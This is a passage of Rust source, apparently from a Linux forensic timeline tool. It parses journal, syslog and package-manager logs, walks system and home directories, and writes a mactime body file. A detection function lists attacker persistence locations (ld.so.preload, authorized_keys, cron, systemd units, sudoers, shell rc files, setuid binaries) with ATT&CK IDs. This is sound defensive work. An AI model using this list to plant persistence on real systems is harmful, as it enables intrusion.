/// One entry of the journal: each field's value, and how many bytes more it has than were kept.
type Fields = HashMap<String, (Vec<u8>, u64)>;

/// The next entry of `journalctl -o export` (<https://systemd.io/JOURNAL_EXPORT_FORMATS/>): lines of NAME=value up
/// to an empty one, or, of a value that isn't one line of text, NAME, its length in 8 bytes, and the value. Of each
/// no more than `most` bytes are kept, and the rest is read past. None at the end, in the middle of an entry too.
fn entry(out: &mut impl BufRead, most: usize) -> Option<Fields> {
    let mut e = Fields::new();
    loop {
        let mut line = Vec::new();
        out.by_ref().take(most as u64).read_until(b'\n', &mut line).ok()?;
        let mut more = 0;
        if line.pop_if(|c| *c == b'\n').is_none() {
            // the rest of the line with its newline; where there is none, the answer was torn off here
            more = out.skip_until(b'\n').ok().filter(|n| *n > 0 && line.len() == most)? as u64 - 1;
        }
        if line.is_empty() {
            return Some(e);
        }
        let (name, value) = match line.iter().position(|c| *c == b'=') {
            Some(i) => (&line[..i], line[i + 1..].to_vec()),
            None => {
                let mut len = [0; 8];
                out.read_exact(&mut len).ok()?;
                let (len, mut value) = (u64::from_le_bytes(len), Vec::new());
                out.by_ref().take(len.min(most as u64)).read_to_end(&mut value).ok()?;
                more = len - value.len() as u64;
                let past = std::io::copy(&mut out.by_ref().take(more), &mut std::io::sink()).ok()?;
                out.read_exact(&mut [0]).ok().filter(|()| past == more)?;
                (&line[..], value)
            }
        };
        // a program can send a field twice: the first counts
        e.entry(String::from_utf8_lossy(name).into_owned()).or_insert((value, more));
    }
}

/// What the journal's answer holds, read as it comes: anybody can write messages of any length into it.
#[derive(Default)]
pub struct Answer {
    /// The events, in the answer's order: the newest first.
    pub events: Vec<Event>,
    /// How many messages there were.
    n: usize,
    /// When the last of them, the oldest, was written.
    oldest: Option<i64>,
}

/// An answer of `journalctl -o export` as events of the kind `source`. Of a message as much is read as is judged,
/// or [`SHORT`] bytes once the long ones have taken their [`ROOM`]; that there is more of it is said.
pub fn journal_events(source: Source, out: &mut dyn Read) -> Answer {
    let mut out = BufReader::with_capacity(1 << 16, out);
    let hasher = std::hash::RandomState::new();
    let (mut a, mut long, mut seen) = (Answer::default(), 0, HashSet::new());
    while let Some(e) = entry(&mut out, if long < ROOM { crate::sys::suspect::JUDGED } else { SHORT }) {
        // (a job with a long command writes the same message each time, every minute of a month: it takes a quarter)
        let more = e.values().map(|v| v.0.len().saturating_sub(SHORT)).sum::<usize>();
        let new = more > 0 && seen.insert(std::hash::BuildHasher::hash_one(&hasher, e.get("MESSAGE").map_or(&[][..], |v| &v.0)));
        long += if new || more > 4 * SHORT { more } else { more / 4 };
        a.n += 1;
        a.oldest = journal_time(&e).or(a.oldest);
        a.events.extend(journal_event(source, &e));
    }
    a
}

/// A field of an entry as text, and how many bytes of it weren't read.
fn field(e: &Fields, name: &str) -> (String, u64) {
    e.get(name).map(|(v, more)| (String::from_utf8_lossy(v).into_owned(), *more)).unwrap_or_default()
}

/// When an entry was written.
fn journal_time(e: &Fields) -> Option<i64> {
    Some(field(e, "__REALTIME_TIMESTAMP").0.parse::<i64>().ok()? / 1_000_000)
}

/// An entry of the journal as an event, if it is one.
fn journal_event(source: Source, e: &Fields) -> Option<Event> {
    let at = journal_time(e)?;
    let id = field(e, "MESSAGE_ID").0;
    let first = |names: &[&str]| names.iter().map(|n| field(e, n)).find(|v| !v.0.is_empty());
    let (event, more) = if let Some((_, what, level)) = UNITS.iter().find(|(i, ..)| *i == id) {
        if what.starts_with("the ") {
            return Some(Event::new(at, Source::Machine, "", what, "journal").flag(*level, if *level == Level::Review { "every time stamp around it may be off (T1070.006)" } else { "" }));
        }
        let (unit, more) = first(&["UNIT", "COREDUMP_EXE", "USER_UNIT"])?;
        (Event::new(at, Source::Service, "", format!("{unit} {what}"), "journal").flag(*level, ""), more)
    } else {
        let (program, (msg, more)) = (first(&["SYSLOG_IDENTIFIER", "_COMM"])?.0, field(e, "MESSAGE"));
        // (of an address that the cut goes through, the @ that tells a password in it can be out of sight)
        let msg = match msg.rsplit_once(' ') {
            Some((front, last)) if more > 0 && last.contains("://") => front.to_string(),
            _ => msg,
        };
        // one that was cut always counts: what makes it an event can be in the rest
        let cut = || (more > 0).then(|| Event::new(at, source, "", format!("{program}: {}", crate::report::process::line_without_secrets(&msg)), "journal"));
        (message(at, &program, &msg, "journal").or_else(cut)?, more)
    };
    if more == 0 {
        return Some(event);
    }
    let event = Event { what: format!("{} ({} of this message weren't read)", event.what, crate::util::fmt_bytes(more)), ..event };
    Some(if event.level == Level::Info { event.flag(Level::Review, "only the start of so long a message was judged: what follows is out of sight") } else { event })
}

/// What the journal gave of one kind.
struct Told {
    source: Source,
    label: &'static str,
    events: Vec<Event>,
    /// When the oldest message that was read was written, if there was one.
    oldest: Option<i64>,
    /// Why this isn't all of it: there were more than [`MAX_MESSAGES`], or journalctl didn't get to its end.
    part: Option<String>,
}

/// How journalctl is asked for one of [`ASKED`]: the newest messages first (-r), because -n together with
/// --since keeps the oldest entries up to systemd 254 and the newest since 255; and as they are (-o export). In
/// JSON one of more than 4096 bytes is null, so that padding would hide a command, and with --all each byte of one
/// that isn't text is a number, for which journalctl itself takes 1.2 GB of memory where the message has 30 MB.
fn question(source: Source, programs: &[&str], from: i64, to: i64) -> Vec<String> {
    let mut argv: Vec<String> = ["journalctl", "-q", "--no-pager", "-o", "export", "-r", "-n"].map(String::from).into();
    argv.extend([MAX_MESSAGES.to_string(), format!("--since=@{from}"), format!("--until=@{to}"), "--output-fields=MESSAGE,MESSAGE_ID,SYSLOG_IDENTIFIER,_COMM,UNIT,USER_UNIT,COREDUMP_EXE".into()]);
    match source {
        Source::Service => argv.extend(UNITS.iter().map(|(i, ..)| format!("MESSAGE_ID={i}"))),
        Source::Kernel => argv.push("_TRANSPORT=kernel".into()),
        _ => argv.extend(programs.iter().map(|p| format!("SYSLOG_IDENTIFIER={p}"))),
    }
    argv
}

/// The journal's part of the window, one kind after the other.
fn journal(ctx: &Ctx, from: i64, to: i64) -> Result<Vec<Told>, String> {
    if !ctx.have("journalctl") {
        return Err("journalctl isn't here".into());
    }
    let mut out: Vec<Told> = Vec::new();
    for (source, label, programs) in ASKED {
        let (argv, source) = (question(*source, programs, from, to), *source);
        let (read, o) = ctx.cmd_reading(&argv.iter().map(String::as_str).collect::<Vec<_>>(), move |out| journal_events(source, out));
        let ended = read.is_some();
        let Answer { mut events, n, oldest } = read.unwrap_or_default();
        let part = if n >= MAX_MESSAGES {
            Some(format!("only the newest {MAX_MESSAGES} messages were read"))
        } else if !o.ok() {
            Some(o.reason())
        } else {
            (!ended).then(|| "journalctl's answer couldn't be read to its end".into())
        };
        events.reverse();
        out.push(Told { source, label, events, oldest, part });
    }
    match out.iter().find_map(|t| t.part.clone()) {
        Some(why) if out.iter().all(|t| t.oldest.is_none() && t.part.is_some()) => Err(why),
        _ => Ok(out),
    }
}

/// Whether the journal has anything from before `from`, so that what it says of the time after is all there was;
/// None where the clock was set since that was written, whose date proves nothing then: a machine without a
/// clock of its own writes its first messages with an old one. Only the system's own journal counts
/// (--system): an account's can go back for years where the system's was cut to its size limit.
fn journal_reaches(ctx: &Ctx, from: i64) -> Option<bool> {
    if !ctx.have("journalctl") {
        return Some(false);
    }
    let o = ctx.cmd(&["journalctl", "-q", "--system", "--no-pager", "-o", "json", "-r", "-n", "1", &format!("--until=@{from}"), "--output-fields=MESSAGE_ID"]);
    let Some(line) = o.out.lines().next() else { return Some(false) };
    let boot = ctx.root.read_string("/proc/sys/kernel/random/boot_id").unwrap_or_default().trim().replace('-', "");
    let set = started_by(line, &boot).is_some_and(|t| another_clock(t, &started()));
    (!set).then_some(true)
}

/// When the machine started, by the clock with which a line of `journalctl -o json` was written; None for one of
/// another start than `boot`, whose clock nothing here can tell.
fn started_by(line: &str, boot: &str) -> Option<i64> {
    let v: serde_json::Value = serde_json::from_str(line).ok()?;
    let seconds = |k: &str| Some(v.get(k)?.as_str()?.parse::<i64>().ok()? / 1_000_000);
    (v.get("_BOOT_ID")?.as_str()? == boot).then_some(())?;
    seconds("__REALTIME_TIMESTAMP")?.checked_sub(seconds("__MONOTONIC_TIMESTAMP")?)
}

/// The same by the clock as it is now, as the first and the last moment it can be by [`started_by`]: the time a
/// machine sleeps isn't counted in the journal (CLOCK_MONOTONIC), so that its start is as much later there as it had
/// slept by then.
fn started() -> RangeInclusive<i64> {
    let clock = |id| {
        // SAFETY: clock_gettime writes into the timespec it is given.
        let mut t: libc::timespec = unsafe { std::mem::zeroed() };
        unsafe { libc::clock_gettime(id, &mut t) };
        t.tv_sec as i64
    };
    let now = clock(libc::CLOCK_REALTIME);
    now - clock(libc::CLOCK_BOOTTIME)..=now - clock(libc::CLOCK_MONOTONIC)
}

/// Whether a clock by which the machine started at `t` was set since: five minutes more or less are none.
fn another_clock(t: i64, started: &RangeInclusive<i64>) -> bool {
    t < started.start() - 300 || t > started.end() + 300
}

/// The stamp a line of syslog's begins with, and the rest of it: the ISO stamps rsyslog writes by default
/// now, or the traditional ones.
fn syslog_line(l: &str, now: i64) -> Option<(i64, &str)> {
    if l.as_bytes().first().is_some_and(u8::is_ascii_digit) {
        let (t, rest) = l.split_once(' ')?;
        Some((moment(t, now)?, rest))
    } else {
        Some((syslog_moment(l.get(..15)?, now)?, l.get(16..)?))
    }
}

/// A message of the kernel without the kernel's own stamp, "[ 3325.226681] ", which rsyslog leaves in front of it on
/// Debian 12 and which the journal doesn't have.
fn without_uptime(msg: &str) -> &str {
    match msg.trim_start().strip_prefix('[').and_then(|r| r.split_once("] ")) {
        Some((t, m)) if t.trim_start().bytes().all(|c| c.is_ascii_digit() || c == b'.') => m,
        _ => msg,
    }
}

/// /var/log/auth.log, secure and the like as events. rsyslog can write a line that comes again as "message
/// repeated 5 times: [ … ]".
pub fn syslog_events(text: &str, file: &str, now: i64) -> Vec<Event> {
    text.lines()
        .filter_map(|l| {
            let (at, rest) = syslog_line(l, now)?;
            // host program[pid]: message
            let (_, rest) = rest.split_once(' ')?;
            let (tag, msg) = rest.split_once(": ")?;
            let program = tag.split('[').next().unwrap_or(tag);
            let again = msg.trim().strip_prefix("message repeated ").and_then(|r| r.split_once(" times: [ ")).and_then(|(n, m)| Some((n.parse::<usize>().ok()?, m.strip_suffix(']')?)));
            let (times, msg) = again.unwrap_or((1, msg));
            let msg = if program == "kernel" { without_uptime(msg) } else { msg };
            let e = message(at, program, msg, file)?;
            Some(if times > 1 { Event { times, until: at, ..e } } else { e })
        })
        .collect()
}

// ------------------------------------------------------------------------------- logs on the disk

/// The last `most` bytes of a log or a history, and how many bytes there are before them. Its access time
/// stays as it is.
pub(super) fn end_of(root: &Root, path: &str, most: u64) -> std::io::Result<(Vec<u8>, u64)> {
    let mut f = super::hash::open_quietly(&root.p(path))?;
    let before = f.metadata()?.len().saturating_sub(most);
    f.seek(SeekFrom::Start(before))?;
    let mut b = Vec::new();
    f.take(most).read_to_end(&mut b)?;
    Ok((b, before))
}

/// The names of a log and of the parts logrotate moved aside, the newest first, and of the compressed ones:
/// NAME, then NAME.1 and NAME.2, or with dateext, the Red Hat family's way, NAME-20261220.
fn parts_of(root: &Root, path: &str) -> (Vec<String>, Vec<String>) {
    let (dir, name) = path.rsplit_once('/').unwrap_or(("", path));
    let mut v: Vec<(i64, bool, String)> = Vec::new();
    for n in root.list(dir) {
        let Some(rest) = n.strip_prefix(name) else { continue };
        let (rest, packed) = match rest.rsplit_once('.') {
            Some((r, "gz" | "xz" | "bz2" | "zst" | "lz4")) => (r, true),
            _ => (rest, false),
        };
        // a higher number is older, a later date newer
        let age = match rest.split_at_checked(1) {
            Some((".", d)) => d.parse::<i64>().ok(),
            Some(("-", d)) if d.len() >= 8 => d.replace('-', "").parse::<i64>().ok().map(|d| -d),
            _ => None,
        };
        v.extend(age.map(|a| (a, packed, format!("{dir}/{n}"))));
    }
    v.sort();
    let (packed, plain): (Vec<_>, Vec<_>) = v.into_iter().partition(|p| p.1);
    (std::iter::once(path.to_string()).chain(plain.into_iter().map(|p| p.2)).collect(), packed.into_iter().map(|p| p.2).collect())
}

/// How a log is written: in lines, or in records of so many bytes.
#[derive(Clone, Copy)]
enum Written {
    Lines,
    Records(usize),
}

/// A log as far as it was read.
#[derive(Default)]
struct Log {
    /// Each part's path and content, the oldest first.
    parts: Vec<(String, Vec<u8>)>,
    /// When it begins, where a line or record says so.
    begins: Option<i64>,
    /// What wasn't read, and why.
    notes: Vec<(String, String)>,
}

/// The newest `most` bytes of a log and its older parts, back to the one that `from` is in. `begins` says when
/// a part begins.
fn read_log(root: &Root, path: &str, from: i64, most: u64, how: Written, begins: impl Fn(&[u8]) -> Option<i64>) -> Log {
    let (names, packed) = parts_of(root, path);
    let mut log = Log::default();
    let mut left = most;
    for name in names {
        if log.begins.is_some_and(|b| b <= from) {
            break;
        }
        if left == 0 {
            log.notes.push((name, format!("not read: the newer parts have {} already", crate::util::fmt_bytes(most))));
            break;
        }
        let room = left;
        let (mut b, before) = match end_of(root, &name, room) {
            Ok(x) => x,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
            Err(e) => {
                log.notes.push((name.clone(), crate::util::unreadable(&name, &e)));
                continue;
            }
        };
        left -= (b.len() as u64).min(left);
        // a part begins in the middle of a line or a record: what is whole comes after it
        let torn = match how {
            Written::Lines if before > 0 => b.iter().position(|c| *c == b'\n').map_or(b.len(), |i| i + 1),
            Written::Lines => 0,
            Written::Records(n) => {
                if !(before + b.len() as u64).is_multiple_of(n as u64) {
                    log.notes.push((name.clone(), format!("its length isn't a whole number of records of {n} bytes: it was cut off, or another kind of machine wrote it")));
                }
                (n - before as usize % n) % n
            }
        };
        b.drain(..torn.min(b.len()));
        let begin = begins(&b);
        if before > 0 && begin.is_none_or(|t| t > from) {
            log.notes.push((name.clone(), format!("only its last {} were read{}", crate::util::fmt_bytes(room), begin.map(|t| format!(", from {} on", stamp(t))).unwrap_or_default())));
        }
        log.begins = begin.or(log.begins);
        log.parts.insert(0, (name, b));
    }
    if let Some(p) = packed.first().filter(|_| log.begins.is_none_or(|b| b > from)) {
        log.notes.push((p.clone(), "compressed parts of a log aren't read".into()));
    }
    log
}

// ------------------------------------------------------------------------------- packages

/// The stamp of a line of the package manager's log: "2026-12-06 10:00:01 …" (dpkg), "2026-12-06T10:00:01+0000 …"
/// (dnf), "[…] …" (pacman).
fn package_stamp(family: Family, l: &str) -> &str {
    match family {
        Family::Debian => l.get(..19).unwrap_or(""),
        Family::Arch => l.trim_start_matches('[').split(']').next().unwrap_or(""),
        _ => l.split(' ').next().unwrap_or(""),
    }
}

/// The package manager's log as events, the changes of one minute and one kind as one: an update of two
/// hundred packages is one thing that happened.
pub fn package_events(family: Family, text: &str, file: &str, now: i64) -> Vec<Event> {
    use crate::sys::packages::{dnf_changes, parse_dpkg_log, parse_pacman_log, Change};
    let by_line = |parse: fn(&str) -> Vec<Change>| text.lines().flat_map(|l| parse(l).into_iter().map(move |c| (package_stamp(family, l), c))).collect::<Vec<_>>();
    let changes = match family {
        Family::Debian => by_line(parse_dpkg_log),
        Family::Rhel => dnf_changes(text),
        Family::Arch => by_line(parse_pacman_log),
        Family::Other => return Vec::new(),
    };
    let mut by: BTreeMap<(i64, String), Vec<String>> = BTreeMap::new();
    for (t, c) in changes {
        let Some(at) = moment(t, now) else { continue };
        let act = match c.action.as_str() {
            "install" | "installed" => "installed",
            "upgrade" => "upgraded",
            "downgrade" => "downgraded",
            "reinstall" => "reinstalled",
            "remove" | "purge" | "erase" | "obsoleted" => "removed",
            a => a,
        };
        let v = by.entry((at - at.rem_euclid(60), act.to_string())).or_default();
        let name = format!("{} {}", c.name, c.version);
        if !v.contains(&name) {
            v.push(name);
        }
    }
    by.into_iter()
        .map(|((at, act), names)| {
            let n = names.len();
            let mut e = Event::new(at, Source::Package, "", if n == 1 { format!("{act} {}", names[0]) } else { format!("{act} {n} packages: {}", ellipsize(&names.join(", "), 300)) }, file);
            e.times = n;
            e
        })
        .collect()
}

// ------------------------------------------------------------------------------- files

/// A file's facts, for its events and for the body file.
#[derive(Clone, Debug, PartialEq)]
pub struct Stat {
    /// Each name as [`super::file::plain_name`] writes it.
    pub path: String,
    pub inode: u64,
    /// The whole st_mode, with the file's type.
    pub mode: u32,
    pub uid: u32,
    pub gid: u32,
    pub size: u64,
    pub atime: i64,
    pub mtime: i64,
    pub ctime: i64,
    /// The birth time, where the file system keeps one (0: it doesn't).
    pub btime: i64,
}

/// The places whose files are looked at: (directory, how deep). Not everything on the disk: where
/// programs, start-up entries, settings, keys and temporary files are, which is where an intruder works
/// too. The homes are added with their dot files.
const PLACES: &[(&str, usize)] = &[
    ("/etc", 8), ("/root", 3), ("/boot", 3), ("/var/spool/cron", 3), ("/var/spool/at", 2), ("/usr/lib/systemd/system", 2), ("/run/systemd/system", 2), ("/usr/lib/modules-load.d", 1), ("/usr/lib/security", 1), ("/usr/lib64/security", 1), ("/usr/lib/x86_64-linux-gnu/security", 1),
    ("/usr/bin", 1), ("/usr/sbin", 1), ("/bin", 1), ("/sbin", 1), ("/usr/local", 8), ("/opt", 5), ("/tmp", 6), ("/var/tmp", 6), ("/dev/shm", 6), ("/srv", 5), ("/var/www", 6),
];
/// What starts something or lets somebody in, below a home, and is read before the rest of it.
const START_DIRS: [&str; 5] = [".ssh", ".config/systemd", ".config/autostart", ".local/bin", ".local/share/systemd"];
/// So many entries of one place are read before it is the next one's turn.
const TURN: usize = 1000;

/// A directory still to be read: its real path (a name can hold bytes that aren't text), the one shown, and
/// how deep to go.
type Dir = (PathBuf, String, usize);

/// One of the [`PLACES`] or a home, as far as it was read.
struct Place {
    name: String,
    todo: VecDeque<Dir>,
    /// The directory being read.
    open: Option<(std::fs::ReadDir, String, usize)>,
    files: Vec<Stat>,
}

impl Place {
    fn new(root: &Root, name: &str, dirs: impl Iterator<Item = (String, usize)>) -> Place {
        Place { name: name.into(), todo: dirs.map(|(d, n)| (root.p(&d), d, n)).collect(), open: None, files: Vec::new() }
    }

    /// There is more to read.
    fn more(&self) -> bool {
        self.open.is_some() || !self.todo.is_empty()
    }

    /// Read `most` entries further; how many there were, a long path counting for several.
    fn turn(&mut self, seen: &mut HashSet<(u64, u64)>, most: usize) -> usize {
        let mut n = 0;
        while n < most {
            let Some((entries, dir, depth)) = &mut self.open else {
                let Some((real, dir, depth)) = self.todo.pop_front() else { break };
                // /bin is a link to /usr/bin on most systems, and a directory of two places is read once
                if let Ok(m) = std::fs::symlink_metadata(&real)
                    && m.is_dir()
                    && seen.insert((m.dev(), m.ino()))
                {
                    self.open = std::fs::read_dir(&real).ok().map(|rd| (rd, dir, depth));
                }
                continue;
            };
            let Some(e) = entries.next() else {
                self.open = None;
                continue;
            };
            let Some((e, m)) = e.ok().and_then(|e| e.metadata().ok().map(|m| (e, m))) else { continue };
            let path = format!("{}/{}", dir.trim_end_matches('/'), super::file::plain_name(e.file_name().as_encoded_bytes()));
            if m.is_dir() && *depth > 1 {
                self.todo.push_back((e.path(), path.clone(), *depth - 1));
            }
            n += 1 + path.len() / PATH;
            self.files.push(stat_of(path, &m));
        }
        n
    }
}

/// Every file of the [`PLACES`] and of the homes, once, at most `most` of them: each place is read breadth
/// first and gets its turn, so that one with very many files (a cache below /var/www, or a /tmp that
/// somebody filled on purpose) runs out by itself and leaves the others whole.
fn places(root: &Root, most: usize) -> Vec<Place> {
    let mut v: Vec<Place> = Vec::new();
    let super::Homes { all: homes, domains, .. } = super::homes_of(root);
    // a component that is a link would show another place's files under this home's name
    let real = |h: &str, d: &str| d.match_indices('/').map(|(i, _)| i).chain([d.len()]).all(|i| std::fs::symlink_metadata(root.p(&format!("{h}/{}", &d[..i]))).is_ok_and(|m| m.is_dir()));
    let start = |h: &str| START_DIRS.iter().filter(|d| real(h, d)).map(|d| (format!("{h}/{d}"), 4)).collect::<Vec<_>>();
    for (p, depth) in PLACES {
        let own = if homes.iter().any(|h| h == p) { start(p) } else { Vec::new() };
        v.push(Place::new(root, p, own.into_iter().chain([(p.to_string(), *depth)])));
    }
    for h in homes.iter().filter(|h| !PLACES.iter().any(|(p, _)| p == h)) {
        // two levels of a home, unless it lies in one of the places, which goes deeper
        let below = PLACES.iter().any(|(p, depth)| h.strip_prefix(p).is_some_and(|r| r.starts_with('/') && r.matches('/').count() + 2 <= *depth));
        v.push(Place::new(root, h, start(h).into_iter().chain((!below).then(|| (h.clone(), 2)))));
    }
    // a domain's directory is one place, however many homes it has: first what lies in it and in its directories, two
    // levels of its homes then, and where programs are started from
    for (d, its) in &domains {
        let its: HashSet<&str> = its.iter().map(String::as_str).collect();
        let below = root.list(d).into_iter().map(|n| format!("{d}/{n}")).filter(|p| std::fs::symlink_metadata(root.p(p)).is_ok_and(|m| m.is_dir()));
        let (theirs, others): (Vec<String>, Vec<String>) = below.partition(|p| its.contains(p.as_str()));
        let starts: Vec<_> = theirs.iter().flat_map(|h| start(h)).collect();
        v.push(Place::new(root, d, [(d.clone(), 1)].into_iter().chain(others.into_iter().map(|p| (p, 1))).chain(theirs.into_iter().map(|h| (h, 2))).chain(starts)));
    }
    let mut seen = HashSet::new();
    let mut left = most;
    while left > 0 && v.iter().any(Place::more) {
        for p in v.iter_mut().filter(|p| p.more()) {
            left = left.saturating_sub(p.turn(&mut seen, TURN.min(left)));
        }
    }
    v
}

/// What to say of the places that weren't read to their end; None where all were.
fn unfinished(v: &[Place]) -> Option<String> {
    let names: Vec<String> = v.iter().filter(|p| p.more()).map(|p| sanitize(&p.name)).collect();
    (!names.is_empty()).then(|| format!("only {} files were looked at, and these places weren't read to their end: {}", v.iter().map(|p| p.files.len()).sum::<usize>(), ellipsize(&names.join(", "), 300)))
}

/// Every file of [`PLACES`] and of the homes, once; and what to say where there were too many.
pub fn walk(root: &Root) -> (Vec<Stat>, Option<String>) {
    let v = places(root, MAX_FILES);
    let cut = unfinished(&v);
    (v.into_iter().flat_map(|p| p.files).collect(), cut)
}

/// The body file of [`walk`]'s files, and what to say where there were too many: a line that starts with #
/// says it in the file as well, which mactime(1) skips.
pub fn bodyfile_of(root: &Root) -> (String, Option<String>) {
    let v = places(root, MAX_FILES);
    let note = unfinished(&v);
    let mut out = note.iter().map(|n| format!("# {n}\n")).collect::<String>();
    for p in &v {
        out.push_str(&bodyfile(&p.files));
    }
    (out, note)
}

/// The facts of one file.
pub fn stat_of(path: String, m: &std::fs::Metadata) -> Stat {
    let btime = m.created().ok().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok()).map_or(0, |d| d.as_secs() as i64);
    Stat { path, inode: m.ino(), mode: m.mode(), uid: m.uid(), gid: m.gid(), size: m.len(), atime: m.atime(), mtime: m.mtime(), ctime: m.ctime(), btime }
}

/// Why a change to this path deserves a look; None for ordinary ones.
fn place_note(p: &str, mode: u32) -> Option<(Level, &'static str)> {
    let exec = mode & 0o111 != 0 && mode & libc::S_IFMT == libc::S_IFREG;
    let name = p.rsplit('/').next().unwrap_or("");
    if exec && ["/tmp/", "/var/tmp/", "/dev/shm/"].iter().any(|d| p.starts_with(d)) {
        return Some((Level::Review, "a program in a temporary directory (T1059, T1105)"));
    }
    if p == "/etc/ld.so.preload" {
        return Some((Level::Alert, "a library loaded into every program (T1574.006)"));
    }
    if name == "authorized_keys" || name == "authorized_keys2" {
        return Some((Level::Review, "who may log in with a key (T1098.004)"));
    }
    if p.starts_with("/etc/cron") || p.starts_with("/var/spool/cron") || p.starts_with("/var/spool/at") {
        return Some((Level::Review, "scheduled work (T1053.003)"));
    }
    if p.contains("/systemd/") && [".service", ".timer", ".socket", ".path", ".conf"].iter().any(|e| name.ends_with(e)) {
        return Some((Level::Review, "what systemd starts (T1543.002)"));
    }
    if p.starts_with("/etc/sudoers") || p.starts_with("/etc/pam.d/") || p.contains("/security/pam_") {
        return Some((Level::Review, "who may become root, and how logins are checked (T1548.003, T1556.003)"));
    }
    if matches!(p, "/etc/passwd" | "/etc/shadow" | "/etc/group") {
        return Some((Level::Review, "the accounts (T1136.001)"));
    }
    if p.starts_with("/etc/profile") || p.starts_with("/etc/bash") || matches!(name, ".bashrc" | ".profile" | ".bash_profile" | ".zshrc" | ".bash_logout") {
        return Some((Level::Review, "runs at every login (T1546.004)"));
    }
    if p.starts_with("/etc/ssh/") || p.starts_with("/etc/modprobe.d/") || p.starts_with("/etc/modules") || p.starts_with("/etc/udev/rules.d/") {
        return Some((Level::Review, "settings an intruder changes to stay"));
    }
    if mode & 0o6000 != 0 && exec {
        return Some((Level::Review, "runs with its owner's or group's rights, whoever starts it (T1548.001)"));
    }
    None
}

/// The files' events in the window: created or replaced, content changed, metadata changed, those of one second as
/// one. Many files of one directory in one minute are one event: an update, an unpacked archive.
pub fn file_events(files: &[Stat], from: i64, to: i64) -> Vec<Event> {
    let in_window = |t: i64| t >= from && t <= to && t > 0;
    let names = crate::sys::proc::user_names();
    // (minute, directory, what) -> the files
    let mut by: BTreeMap<(i64, String, &'static str), Vec<(&Stat, i64)>> = BTreeMap::new();
    for f in files {
        // the private directories systemd makes for a service (PrivateTmp=), not what is in them
        if f.mode & libc::S_IFMT == libc::S_IFDIR && (f.path.starts_with("/tmp/systemd-private-") || f.path.starts_with("/var/tmp/systemd-private-")) && f.path.trim_start_matches("/var").split('/').count() <= 4 {
            continue;
        }
        let dir = f.path.rsplit_once('/').map_or("/", |(d, _)| if d.is_empty() { "/" } else { d }).to_string();
        let mut add = |t: i64, what| by.entry((t - t.rem_euclid(60), dir.clone(), what)).or_default().push((f, t));
        if in_window(f.btime) {
            // many programs save by writing a new file over the old one, which then is born anew
            add(f.btime, "created or replaced");
        }
        // a new file's content and metadata change as it is made
        if in_window(f.mtime) && f.mtime.abs_diff(f.btime) > 1 {
            add(f.mtime, "content changed");
        }
        if in_window(f.ctime) && f.ctime.abs_diff(f.btime) > 1 && f.ctime.abs_diff(f.mtime) > 1 {
            add(f.ctime, "mode, owner, name or times changed");
        }
    }
    let mut out = Vec::new();
    for ((minute, dir, what), v) in by {
        let (noted, plain): (Vec<_>, Vec<_>) = v.into_iter().partition(|(f, _)| place_note(&f.path, f.mode).is_some());
        let one = |(f, t): &(&Stat, i64)| {
            let e = Event::new(*t, Source::File, names.get(&f.uid).cloned().unwrap_or_else(|| f.uid.to_string()), format!("{} {what}", f.path), "file times");
            match place_note(&f.path, f.mode) {
                Some((l, why)) => e.flag(l, why),
                None => e,
            }
        };
        for part in [noted, plain] {
            if part.len() > 12 {
                let names: Vec<&str> = part.iter().map(|(f, _)| f.path.rsplit('/').next().unwrap_or("")).collect();
                let mut e = Event::new(minute, Source::File, "", format!("{} files in {dir} {what}: {}", part.len(), ellipsize(&names.join(", "), 200)), "file times");
                e.times = part.len();
                if let Some((_, why)) = place_note(&part[0].0.path, part[0].0.mode) {
                    e = e.flag(Level::Review, why);
                }
                out.push(e);
            } else {
                out.extend(part.iter().map(one));
            }
        }
    }
    out
}

/// The files as a body file for mactime(1): `MD5|name|inode|mode|UID|GID|size|atime|mtime|ctime|crtime`,
/// the format of The Sleuth Kit 3 and later. The MD5 is left at 0: hashing every file would change what
/// is being looked at more than it tells.
pub fn bodyfile(files: &[Stat]) -> String {
    let mut out = String::new();
    for f in files {
        let kind = match f.mode & libc::S_IFMT {
            libc::S_IFDIR => 'd',
            libc::S_IFLNK => 'l',
            libc::S_IFCHR => 'c',
            libc::S_IFBLK => 'b',
            libc::S_IFIFO => 'p',
            libc::S_IFSOCK => 'h',
            _ => 'r',
        };
        // the separator can't stand in a name
        let name = sanitize(&f.path).replace('|', "%7C");
        out.push_str(&format!("0|{name}|{}|{kind}/{kind}{}|{}|{}|{}|{}|{}|{}|{}\n", f.inode, crate::sys::fileperm::mode_string(f.mode & 0o7777), f.uid, f.gid, f.size, f.atime, f.mtime, f.ctime, f.btime));
    }
    out
}

// ------------------------------------------------------------------------------- together

/// When the programs that still run were started.
fn program_events(from: i64, to: i64) -> Vec<Event> {
    let names = crate::sys::proc::user_names();
    let boot = crate::util::read("/proc/stat").lines().find_map(|l| l.strip_prefix("btime ").and_then(|t| t.trim().parse::<i64>().ok())).unwrap_or(0);
    let tck = crate::sys::proc::clk_tck().max(1) as i64;
    let me = std::process::id() as i32;
    let mut out = Vec::new();
    for pid in crate::sys::proc::pids() {
        let raw = crate::util::read(&format!("/proc/{pid}/stat"));
        let Some(s) = crate::sys::proc::parse_stat(&raw) else { continue };
        let at = boot + s.6 as i64 / tck;
        if pid == me || crate::sys::proc::is_kernel_thread(&raw) || at < from || at > to {
            continue;
        }
        let uid = std::fs::metadata(format!("/proc/{pid}")).map(|m| m.uid()).unwrap_or(u32::MAX);
        let cmd = crate::report::process::shown_command(pid, &crate::sys::proc::command_line(pid));
        out.push(Event::new(at, Source::Program, names.get(&uid).cloned().unwrap_or_else(|| uid.to_string()), format!("{} started, still running (PID {pid})", ellipsize(&cmd, 200)), "/proc"));
    }
    out
}

/// Events that repeat (the same account doing the same, a job that runs every minute) folded into the
/// first, which gets how often and the last time.
fn merge(events: Vec<Event>) -> Vec<Event> {
    let mut seen: HashMap<(Source, String, String, i64), usize> = HashMap::new();
    let mut out: Vec<Event> = Vec::new();
    for e in events {
        // logins and changes stay one by one: each has its own meaning; refusals go by the hour
        let hour = match e.source {
            Source::Job | Source::Service | Source::Kernel => 0,
            _ if refused(&e) => 1 + e.at / 3600,
            _ => {
                out.push(e);
                continue;
            }
        };
        match seen.entry((e.source, e.who.clone(), e.what.clone(), hour)) {
            Entry::Occupied(i) => {
                let first = &mut out[*i.get()];
                first.times += e.times;
                // two long commands can differ where both were cut: what is said is the worst of them
                if e.level < first.level {
                    (first.level, first.why) = (e.level, e.why);
                }
                first.until = first.until.max(e.until).max(e.at).max(first.at);
                first.at = first.at.min(e.at);
            }
            Entry::Vacant(v) => {
